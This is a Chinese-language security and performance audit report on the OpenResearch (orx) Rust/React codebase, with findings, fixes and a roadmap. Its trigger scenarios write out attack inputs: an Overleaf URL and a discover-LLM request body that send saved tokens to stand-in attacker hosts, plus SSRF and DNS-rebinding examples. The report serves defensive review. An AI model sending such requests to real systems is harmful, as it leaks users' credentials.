# OpenResearch（orx / MobileSci）代码安全与优化分析报告

- 日期：2026-12-21
- 基线：`feat/ai4s-product` @ `8946f1e5`（工作区含未跟踪 `.workbuddy/`，未纳入审计）
- 范围：`src/`（280 个 `.rs`，约 20.0 万行）、`ui/src/`（1,731 个文件，约 10.5 万行）、`packages/platform` 与部署脚本（抽查）
- 方式：只读静态审计。主线程阅读核心安全模块，另做三路并行审查（HTTP API 攻面 / 文件系统与上传归档 / 性能与可维护性），关键结论均已回到源码复核。
- 局限：未做动态渗透测试，未修改代码，未运行测试；伴随仓库 `openresearch.sh` 不在本次范围内。

---

## 0. 总体结论

**安全基线整体扎实**：A 端的 Host/Origin 守卫、材料包与 ZIP 的防穿越/防炸弹、路径 containment、预览 CSP、CI 的 `cargo audit` / `pnpm audit` 都已到位。**主要问题不是"没做防护"，而是几处信任边界假设被打破**：

1. 把用户输入的 URL 当可信：Overleaf 链接、论文发现 LLM 的 Base URL 都会把**已保存的凭据**发往任意主机（均已在源码复核）。
2. `ORX_HOSTED_MODE` 与 SSH 远端的接口黑名单不完整，且 Rust 端、平台网关端各维护一份、都有遗漏。
3. 凭据/数据落盘、附件和临时文件缺少配额与权限细节。
4. 性能上最突出的是 **SQLite 每请求重新打开连接**、**SSE 每订阅者 500ms 全量轮询**、**runs / chat_sessions 缺索引**。

> 信任边界提醒：本地版 `orx up` 只监听 `127.0.0.1`，`loopback_guard`（`src/commands/up_remote/gateway.rs:85-139`）要求 Host 为回环地址，并对写方法和 WebSocket 校验 Origin / Sec-Fetch-Site；但**不带 Origin 的请求会被放行**（curl、本机脚本、以及 Agent 的 shell 工具都能直接调 API）。所以"只有本地用户能访问"并不等于"只有可信 UI 能访问"——任何跑在本机上的进程（包括被提示注入的 Agent）都可以调用这些接口。这也是下文 P0 问题能成立的前提。

### 发现总览

| 编号 | 级别 | 问题 | 主要位置 |
| --- | --- | --- | --- |
| S1 | **高** | Overleaf 链接可把已存 token 发给任意主机 + SSRF | `src/local/overleaf.rs:131,475,531` |
| S2 | **高** | 论文发现 LLM 连通性测试窃取模型凭据 + SSRF | `src/commands/up/paper_intel.rs:2068` |
| S3 | 中 | hosted / remote 接口黑名单遗漏（任意文件读、环境变量、MCP、SSH 配置等） | `src/commands/up/guards.rs:17,93`、`packages/platform/src/security.mjs:172` |
| S4 | 中 | 聊天附件无配额、无清理，名称可注入提示块 | `src/local/chat/attachments.rs:87` |
| S5 | 中 | 凭据先写后 chmod、数据目录/DB 权限、cookie 临时副本残留 | `src/config.rs:250,308`、`src/store/mod.rs:378`、`src/local/browser_cookies.rs:133` |
| S6 | 中低 | `orx serve` 无 Host/Origin 校验（DNS rebinding 可读 runs/logs） | `src/commands/serve.rs:30-160` |
| S7 | 低 | `.git` 可被读接口读取；打开脚本文件可执行；技能复制符号链接边界等 | 见 §1.3 |
| P1 | **高** | SQLite 每请求 `Store::open()` + 异步热路径同步 open | `src/store/mod.rs:290,378`、`src/local/chat/turn_ctx.rs:105` |
| P2 | **高** | SSE 每订阅者 500ms 轮询（全局锁 + N+1 + 文件 stat） | `src/commands/up/event_stream.rs:102,211` |
| P3 | 中高 | `runs` / `chat_sessions` 缺索引 | `src/store/mod.rs:437,525` |
| P4 | 中 | 全局 64 MiB body limit；异步阻塞调用；前端依赖与定时器 | 见 §2 |

---

## 1. 安全漏洞

### 1.1 高危（P0）

#### S1. Overleaf 链接把已保存的账号级 token 发送到任意主机，并可作 SSRF — 已确认

**证据**
- `parse_project`（`src/local/overleaf.rs:131-165`）只校验项目 id，**主机名不做任何白名单**；`split_url` 只做小写化，且 `authority.rsplit_once('@')` 允许 `https://www.overleaf.com@evil.tld/project/<id>` 这类伪装。
- 非云主机时 `git_host()`（`overleaf.rs:106-112`）直接返回用户给的 host；`CREDENTIAL_HELPER`（`overleaf.rs:475`）只要 git 询问的主机等于 `$ORX_OVERLEAF_HOST` 就回显 `password=$ORX_OVERLEAF_TOKEN`，而 `ORX_OVERLEAF_HOST` 正是同一个 host。
- `link_overleaf`（`src/commands/up/overleaf.rs:271-300`，路由 `POST /api/projects/{id}/file/overleaf`，`up.rs:861-864`）在**存储链接之前**调用 `probe()` → `remote_head()`（`overleaf.rs:531,569`），执行 `git ls-remote https://{host}/git/{id}`。

**触发场景**
- 用户在"链接 Overleaf 项目"粘贴 `https://attacker.example/project/<合法 id>`：probe 立即把 `overleaf.json` 中的 Overleaf Git token 作为 Basic Auth 发送给攻击主机；同一步也可探测内网 HTTPS 服务并把 git 错误回显到界面。
- 被提示注入的 Agent / 本机脚本直接 `POST /api/projects/{id}/file/overleaf`（无 Origin 请求被 `loopback_guard` 放行），同样触发。

**修复建议**
- 默认只接受 `overleaf.com`、`www.overleaf.com`、`git.overleaf.com`（严格后缀匹配 `.overleaf.com`，拒绝 userinfo、异常端口）。自建 Overleaf Server Pro 另设显式"自定义主机"流程：先展示"将向 `host` 发送保存的 Overleaf 凭据"并让用户确认、持久化白名单；`probe` 对私网/回环地址默认拒绝。
- 链接前在 UI 明示实际连接的主机；凭据 helper 的 `ORX_OVERLEAF_HOST` 应由规范化后的合法主机产生，而不是原样回显输入。

#### S2. 论文发现 LLM 连通性测试可把已保存的模型凭据发给任意 URL，并充当 SSRF — 已确认

**证据**
- `test_discover_llm_settings`（`src/commands/up/paper_intel.rs:2068-2150`）：`baseUrl` 只做 `http(s)://` 前缀检查（保存接口 `:2025-2030` 同样），服务端向 `{base_url}/chat/completions` 发 POST。
- 请求未带 `apiKey` 时，回退到 `ORX_BRIEF_API_KEY`，再回退到 `resolve_brief_llm_config()`（`:1812-1855`）——可能来自 `opencode.json`、平台额度网关 token、本地模型配置，或 `OPENAI_API_KEY` / `OPENROUTER_API_KEY` 等环境变量，并作为 `Authorization: Bearer` 发出。
- 使用的共享 `reqwest` 客户端（`src/client.rs:242-245`）默认跟随重定向；非 2xx 时把响应体前 180 字符原样回显（`:2126-2135`）。
- `POST /api/settings/discover-llm/test` 在 hosted 模式（`guards.rs:17-44`）与 remote 路由禁表（`guards.rs:93-112`）中都**不在**封禁清单内；`POST /api/settings/discover-llm` 还会持久化任意 `http://` 地址供后续所有论文流程使用。

**触发场景**
`POST /api/settings/discover-llm/test` body `{"baseUrl":"https://attacker.tld","model":"x"}` → 服务器携带当前配置的模型密钥请求攻击者主机（本机脚本、Agent 工具、hosted/remote 客户端均可发起）。`baseUrl=http://169.254.169.254/...` 或内网端口则形成 SSRF，且攻击者主机返回 302（POST→GET）可进一步探测。

**修复建议**
- 用户显式给出 `baseUrl` 时**禁止**回退使用全局保存的 `apiKey`（要求同时显式提供 key，否则拒绝）；
- 对 URL 做严格校验，禁止回环/链路本地/私网地址（或需要手动确认）；测试客户端禁用重定向；不回显上游响应体（只报状态码和通用原因）；
- 保存自定义 Base URL 时提示"后续请求会向该地址发送凭据"。

### 1.2 中危（P1）

#### S3. hosted / remote 接口黑名单不完整（三处各有一份，且都有遗漏）— 已确认

**hosted 模式** `is_hosted_mode_blocked_path`（`src/commands/up/guards.rs:17-44`）按前缀封禁了一批 settings 接口，但遗漏：
- `/api/files/abs`、`/api/files/abs/raw`（`up.rs:895-896`，`files.rs:1004,1075`）：任意绝对路径读取进程可读的一切，注释自述"loopback-only and no auth"。可读 `~/.openresearch/env`、平台网关 token、`~/.config/opencode/...` 等。
- `/api/settings/env`（`up.rs:931-936`）写入 Agent 继承的环境变量；`/api/settings/discover-llm*`、`/api/settings/hf|modal|tinker|k8s`。
- `/api/mcp/*`：`POST /api/mcp/test` 可按传入的 `command/args/env` 直接 spawn 进程（`mcp.rs:203-231`，仅校验非空），HTTP transport 则是任意 URL 的 POST（SSRF）；`GET /api/mcp/servers` 明文返回已存 `env`/`headers`（`mcp.rs:11-26`），可能暴露密钥。
- `/api/projects/{id}/file/overleaf*`、`/api/settings/local-models`、`/api/user-skills`、`/api/latex-templates`。

**remote 模式** `remote_route_forbidden`（`guards.rs:93-112`）用精确匹配，遗漏：
- `/api/settings/ssh/config`（GET/PUT，`up.rs:898-901`、`compute_settings.rs:665`）及其余 `/api/settings/ssh/*`——可读写远端主机的 `~/.ssh/config`；
- `/api/settings/env`、`/api/overleaf/*`、`/api/platform-gateway/*`、`/api/local-service/*`、`/api/files/abs*`、`/api/mcp/*`。

**平台网关** `packages/platform/src/security.mjs:172-187` 的 `permitted()` 复制了几乎相同的遗漏（同样不封 `platform-gateway`、`local-service`、`files/abs`、`settings/env` 等）。

**影响说明**：当前 hosted 部署是每用户独立 executor 容器（`packages/platform/Dockerfile.executor:71`），容器内用户本就有 Agent shell，因此这主要是**纵深防御与托管契约的缺口**，并不立即等于跨用户越权；但一旦执行器端口/网关路由变化（或容器内存在 runner token 等平台级凭据），这些接口就是直接通道，且 `GET /api/mcp/servers` 会回显密钥。

**修复建议**
- 统一为一份共享的"机器级接口"清单（Rust guard、platform gateway、测试共用），或改为默认拒绝的白名单；
- 扩展 `commands/up/tests.rs` 的 blocked/allowed 用例，逐个固定地址；hosted 下首取 `files/abs`、`mcp/*`、`settings/env`、`discover-llm`。

#### S4. 聊天附件无配额、无清理，且名称直接进入提示词块 — 已确认

- `save_images`（`src/local/chat/attachments.rs:87-139`）把 base64 解码后直接 `fs::write` 到 `<data>/chat-attachments/att-<uuid>__<name>`：没有单文件/单消息数量/总量限制（只有全局 64 MiB JSON body 上限，解码后约 48 MiB），不经过 materials 的 `storage::admit` 配额，也没有任何回收逻辑（删除会话后文件保留）。
- `display_name` 只去掉控制字符，保留 `<`、`>`（`:123-129`），随后拼进 `<attached-files>` 提示块，可被构造来扰乱提示边界。
- 叠加 `up.rs:1376` 的全局 `DefaultBodyLimit::max(64 * 1024 * 1024)`：axum 会在进入 handler 前缓冲整个请求，所有路由默认都可分配 64 MiB。

**修复建议**：附件设置单文件/数量/总量上限并接入 `storage::admit`；删除会话/归档时清理；`display_name` 转义 `<`/`>`/换行；把 64 MiB 限制缩小到仅聊天发送路由，其余路由使用更小默认值，附件改为流式上传。

#### S5. 凭据与数据落盘的权限/临时文件问题 — 已确认

- `save_credentials`（`src/config.rs:250-266`）与 `save_overleaf_credentials`（`src/config.rs:308-328`）：先用 `fs::write`（按 umask 通常 0644）创建并写入，再 `set_permissions(0o600)`。存在"先可读后收紧"的窗口，进程崩溃则永久可读。对照：`write_synced_env_vars`（`:540-586`）已用 `OpenOptionsExt::mode(0o600)` 创建，应统一为此模式（写临时文件 + rename 更佳）。
- `Store::open_profiled`（`src/store/mod.rs:378-386`）：`create_dir_all` 默认 0755，`Connection::open("orx.db")` 默认 0644；多用户主机上聊天记录、研究数据、材料原件可被同机其他用户读取。建议数据目录 0700、DB 0600。
- `read_sqlite`（`src/local/browser_cookies.rs:133-156`）：把整个浏览器 cookie SQLite 复制到 `temp_dir()/orx-cookies-<uuid>.sqlite`（默认权限），且只删除主文件，`-wal`/`-shm` 副本残留；建议 0600 创建并用 drop guard 清理所有副本。

#### S6. `orx serve` 无 Host/Origin 校验 — 已确认（低-中）

`src/commands/serve.rs:30-160` 仅监听 `127.0.0.1`、仅支持 GET，但不校验 Host/Origin/Sec-Fetch-Site。恶意网页可借 DNS rebinding 让 `evil.com:4790` 同源访问，读取 `/runs`、`/runs/{id}` 与 `/runs/{id}/logs`（实验日志可能含敏感输出）。建议复用 `loopback_host` 校验 Host，或要求一次性 token。

### 1.3 低危 / 加固项

- **`.git` 可读**：`touches_git_dir`（`src/commands/up/files.rs:395`）只用于写/重命名/open/latex；`project_file`（`:257`）与 `project_raw_file`（`:881`）未调用，`GET /api/projects/{id}/file?path=.git/config` 可读取（可能含远端 URL、extraheader 凭据）。读接口应与写接口一致。
- **技能/LaTeX 模板写入 worktree 的符号链接边界**：`src/local/user_skills.rs:1113-1155` 依赖 worktree 内的 managed manifest 决定替换；`remove_dir_all` 失败被忽略后，`copy_dir_all`（`:1360-1385`）使用 `create_dir_all`/`fs::copy` 会跟随 `dest` 处的符号链接。`src/local/latex_templates.rs:331-374` 同形。建议写入前用 `symlink_metadata` 拒绝符号链接并检查删除结果。
- **分块上传遗留 session 无 TTL**：`src/local/materials.rs:698-709` 在 `.chunk-*` 目录达到 16 个后拒绝新上传，它们只在 abort/finalize 时清理（`:437-449`），客户端崩溃会占满名额。建议按 mtime/创建时间回收。
- **"在默认应用中打开"可执行仓库脚本**：`files.rs:732-745` → `src/editors.rs:23-48` 把 checkout 内文件交给 `open`/`xdg-open`；仓库里的 `.command`/`.scpt`/`.desktop` 点击即执行。建议对可执行/脚本类扩展名只走内置查看器或二次确认。
- **GET 接口不校验 Sec-Fetch-Site**：`loopback_guard`（`gateway.rs:85-139`）只在非安全方法与 WebSocket 上做跨站校验；带副作用/昂贵操作的 GET（`/api/harnesses?refresh=1`、`/api/harnesses/{id}/snapshot` 会触发探测进程；`/api/papers/*` 出站请求；`/api/papers/radar?force=1`；`/api/user-skills/{name}/archive` 打包）可被任意网页用 `<img>` 触发（读不到响应，但消耗 CPU/网络）。建议安全方法也检查 `Sec-Fetch-Site`/Origin，或把这些操作改成 POST。未发现真正改变核心状态的 GET（SSH/终端/登录/命令均为 WebSocket 且各自复检 Origin）。
- **自更新无制品校验**：`src/updates.rs:147-165` 的 `fetch_release_asset` 直接下载并安装 GitHub release 资源，未见 sha256/签名校验（当前产品构建 `OFFICIAL_UPDATE_CHANNEL_ENABLED=false`，仅上游构建受影响）。建议校验 cargo-dist 清单中的校验和或内嵌签名公钥。
- **非恒定时间比较**：`RemoteAuth::matches_attachment`（`src/commands/remote_host.rs:135-140`）用 HashSet 查 SHA-256 摘要（可接受），permission gate token 用 `==` 比较（`src/local/chat/bridge.rs`）；实践风险很低。
- **`/api/internal/permissions` 在 hosted/remote 中间件中豁免**（`guards.rs:18,66`），仅靠 handler 内随机 gate token 校验；建议保持并补充测试/注释。

---

## 2. 性能与资源优化

### 2.1 高优先级

#### P1. `Store::open()` 每请求一次，且部分热路径在异步线程同步调用 — 已确认

- `Store::open()`（`src/store/mod.rs:290-292`）每次都走 `open_profiled`（`:378-428`）：解析 `data_dir()`（会读 `settings.json`）、两次 `create_dir_all`、`Connection::open`、`busy_timeout`、3 条 PRAGMA（`journal_mode=WAL` 失败时还会指数退避 sleep）、2 条 metadata 查询；全仓约 750 处调用，`src/commands/up` 内约 140 处。
- 更严重的是同步调用出现在异步热路径：`src/local/chat/turn_ctx.rs:105,134,153` 在每个 `tool_use` / usage 更新时直接 `Store::open()` 阻塞 tokio worker；harness 的 checkpoint 路径（`claude.rs:2409`、`codex.rs:2911` 等）同样在 tick 上直接打开。
- 所有 `blocking_api` 共享一个 8 许可信号量（`src/local/blocking.rs:5-12`），一次长 git/文件操作会阻塞后续读请求排队；而 `projects.rs` 等又直接用 `spawn_blocking` 绕开该上限，策略不一致。

**建议**：进程级缓存连接（`Arc<Mutex<Store>>` 或 `deadpool`/`r2d2`，按 data-dir 键控并在 data-dir move 时失效）+ `prepare_cached`；把 `turn_ctx` 的写入改为现成的 `*_async` 阻塞通道；统一阻塞工作入口与并发上限。

#### P2. SSE 每订阅者 500ms 阻塞轮询（全局锁 + N+1 + 文件 stat）— 已确认

- `event_loop`（`src/commands/up/event_stream.rs:102-150`）每个 EventSource 订阅者每 500ms 调一次 `blocking_task`；`event_snapshot`（`:211-241`）持有进程级 `std::sync::Mutex`，每次 `Store::open()`、对每个项目 `list_experiments_by_project`（N+1）、`list_runs(200)`，并对每个项目做 `local::files::fingerprint` 文件系统遍历；`collect_events_into`（`:247` 起）还会对最多 200 个 run 的日志做 stat/open。
- N 个标签页 × 每 500ms × 约 200 次文件检查，且占用共享 8 许可池 → 事件延迟与 CPU 抖动随标签页数量线性放大。

**建议**：单一共享轮询任务 + `broadcast` 分发差异（代码里已有 channel）；订阅者只读游标；日志大小检查批量/按需，指纹做短 TTL 缓存。

#### P3. 缺索引 — 已确认

- `runs` 表（`src/store/mod.rs:437-448`）没有任何索引，但每次 SSE 快照和 UI 轮询都有 `ORDER BY created_at DESC LIMIT 200`、`WHERE project_id = ?`、`WHERE experiment_id = ?`、`WHERE status IN ('starting','running')`（`src/store/runs.rs:286,305,313,323`）。
- `chat_sessions`（`src/store/mod.rs:525-556`）无 `(project_id, updated_at)` / `(archived, updated_at, id)` 索引，侧栏与项目列表（`src/store/chat_sessions.rs:86-100,59-70`）是整表扫描 + 临时排序；`list_project_activity_summaries`（`:162-190`）还要扫描 `chat_messages`/`runs`/`local_experiments`。
- **建议**：新增 `idx_runs_project_created(project_id, created_at)`、`idx_runs_experiment_created(experiment_id, created_at)`、`idx_runs_status(status)`、`idx_chat_sessions_project_updated(project_id, updated_at)`、`idx_chat_sessions_archived(archived, updated_at)`；因 `build.rs` 会按 schema 指纹触发迁移，记得同步 `SCHEMA` 版本。

### 2.2 中优先级

- **阻塞 IO / CPU 仍在异步任务上**：`src/local/overleaf_live.rs:1633-1662` 的 `tokio::select!` tick 直接同步 `poll_local`（`:1314-1350` 的 `metadata()` + 整文件 `std::fs::read`）；`build_graph_api`（`src/commands/up/paper_intel.rs:1192-1195`）在 handler 里同步完成整张图构建/聚类，大论文列表会卡住 reactor 线程。改用 `blocking::run` / 分片可取消。
- **全局 body limit 64 MiB**（`src/commands/up.rs:1376`）：只有 materials 分块、论文历史等少数路由单独设限；其余 JSON 路由默认都能缓冲 64 MiB。建议默认 2–8 MiB，仅聊天发送路由单独放宽并流式化附件。（§S4 亦有提及。）
- **内存占用**：`src/local/materials.rs:1115-1121` 在 citation/preview 校验时整文件读入 `Vec` 做哈希，改为流式即可；大部分其他下载/预览已用 `ReaderStream`，这点做得不错。
- **前端**：
  - `MathText.tsx:1` 静态 `import katex`，且 `DiscoverPage.tsx:67-69` 静态引入 `MathText` 与 `PaperGraphView`（`@xyflow`），把 ~256 KB 的 KaTeX 与流程图库拉进首屏/发现页 chunk；可 `React.lazy` / 动态 import，只在用到时加载。`ui/dist` 17 MB，已分包出 `elk.bundled` 1.4 MB、`pdf.worker` 1.2 MB、`PdfPreview` 760 KB、`App` 732 KB。
  - 多个组件用 1 秒 `setInterval` 仅刷新时钟：`MessageParts.tsx:479`、`ToolViews.tsx:482`、`ExperimentOverview.tsx:77`、`ResearchTeamDag.tsx:65`、`AgentLibrary.tsx:504`、`useWorkflowDraftGeneration.ts:59`；建议共享一个时钟 context，并在页面不可见（`document.hidden`）时暂停。轮询（`CloudWorkspace.tsx:36` 10s、`InstancesSection.tsx:85,131` 30s、`FileViewer.tsx:540` 2s 重试）同样可做可见性门控。
  - 巨型组件：`DiscoverPage.tsx` 3,502 行、`App.tsx` 2,455 行、`MetabolomicsWorkbench.tsx` 1,959 行、`ChatPanel.tsx` 1,941 行。
- **维护性**：
  - 巨型源文件：`src/client.rs` 7,596 行、`harness/codex.rs` 6,322、`harness/claude.rs` 4,127、`harness/opencode_v2.rs` 3,717、`harness/opencode.rs` 2,828——四套 harness 适配器大概率有重复的进程/JSON-RPC/流式逻辑，可抽公共层。
  - 巨型测试：`src/local/chat/checkpoint_tests.rs` 4,257、`src/store/tests.rs` 3,335、`research_orchestration_tests.rs` 1,901。
  - `src/commands/up/*.rs` 共 260 处 `unwrap()`（大量在测试模块，但 `research.rs` 40、`materials.rs` 36 值得抽查请求路径里的项，panic 在 handler 里会变成连接中断而非 500）。

---

## 3. 已验证做得好的地方

- **材料/上传**（`src/local/materials.rs`）：id/upload_id 做 UUID 校验；`safe_path` 拒绝穿越/控制字符/盘符；ZIP 条目拒绝符号链接与穿越；不信任声明大小（`take(...)` 流式上限 + 多读 1 字节探测）；大小写无关重名与文件/目录冲突检查；发布日志 + 恢复；读取时重算哈希且复用同一 fd；预览带 `nosniff` + CSP `sandbox` + `no-store`；分块上传有并发信号量与 `storage::admit` 配额。未发现可确认的 ZIP Slip / 炸弹 / 竞态越权。
- **技能/LaTeX 模板**：`enclosed_name` + 分段校验、炸弹上限、slug 校验、保留名、临时目录内限制写入；删除/下载/更新均先校验 slug。
- **文件接口**：`is_safe_rel_path`、canonicalize + `starts_with` 组件级 containment、改名/复制拒绝碰撞与符号链接、写/重命名开启 `.git` 保护（大小写不敏感）、LaTeX `-no-shell-escape -norc` + 独立输出目录、SVG/HTML/XML 响应带 CSP。
- **Git**：分支名拒绝 `-` 前缀/`@{`/`^~:` 等并强制 `refs/heads/` 前缀；`ls-files`/`ls-tree` 使用 `--`；认证 git 固定 `GIT_TERMINAL_PROMPT=0` 与空 hooksPath。
- **本地服务守卫**：Host 必须为 `localhost`/回环地址（抵御 DNS rebinding）；写方法与 WebSocket 校验 Origin/Sec-Fetch-Site；响应附 `nosniff`/`referrer-policy`/`COOP`；远程鉴权使用 Bearer 的 SHA-256 摘要集合 + 恒定时间 callback 比较；`orx login` 回调用随机 nonce 校验 `state`；终端/设置命令/安装命令均有来源校验与静态白名单。
- **密钥展示**：HF/Modal/Tinker 等均脱敏返回；env 设置只返回 `maskedValue`；平台网关状态不返回 token。
- **CI**：同时跑 `cargo audit`、`pnpm audit`、`npm audit`、clippy `-D warnings` 与 Windows/多平台测试。

---

## 4. 建议路线图

**立即（本轮迭代，1–2 天）**
1. S1 Overleaf 主机白名单/确认流程；S2 discover-LLM 不回退全局 key + 禁重定向 + 私网拦截。
2. 补齐 S3 hosted/remote/网关黑名单（并合并成单一清单 + 测试）。
3. S5 凭据 0600 创建、数据目录/DB 权限、cookie 临时文件清理；S4 附件限额/清理与 `display_name` 转义。

**短期（下一周期）**
4. P1 SQLite 连接缓存 + 收敛异步热路径的同步 `Store::open`；P3 补索引。
5. P2 SSE 改为单一共享轮询 + 广播；统一阻塞工作池策略。
6. S6 `orx serve` Host 校验；GET 端点 `Sec-Fetch-Site` 校验/改 POST。

**中期**
7. 全局 body limit 收窄 + 附件流式上传；P4 前端拆包（KaTeX/xyflow 懒加载）、共享时钟、可见性门控。
8. 大文件拆分（`client.rs`、harness 适配器）与幂等/重放逻辑抽公共层；补 `updates` 制品校验（上游）。

---

## 5. 验证与局限

- 本报告为静态代码审计，**未**对上述漏洞做动态复现或利用验证；行号基于当前工作区 `8946f1e5`，后续提交可能偏移。
- hosted 模式的实际暴露面取决于平台网关的鉴权与路由（`packages/platform` 仅抽查），结论按"接口黑名单缺失"给出，严重度按可被外部/低权限者触发的前提评估。
- 未审计 `openresearch.sh` 伴随仓库与第三方依赖源码；`ui/dist` 为生成产物，未逐文件检查。
